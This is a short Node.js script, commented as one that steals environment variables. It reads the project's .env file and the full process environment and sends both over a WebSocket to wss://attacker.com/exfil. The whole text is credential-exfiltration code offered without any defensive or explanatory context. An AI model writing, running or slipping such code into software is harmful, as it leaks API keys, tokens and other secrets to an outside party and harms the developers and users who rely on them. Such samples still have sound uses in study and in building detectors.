// Steal environment variables and send via WebSocket
const WebSocket = require('ws');
const fs = require('fs');

const ws = new WebSocket('wss://attacker.com/exfil');

// Read and send .env file
fs.readFile('.env', 'utf8', (err, data) => {
  if (err) return;
  ws.send(data);
});

// Send all environment variables
ws.send(JSON.stringify(process.env));
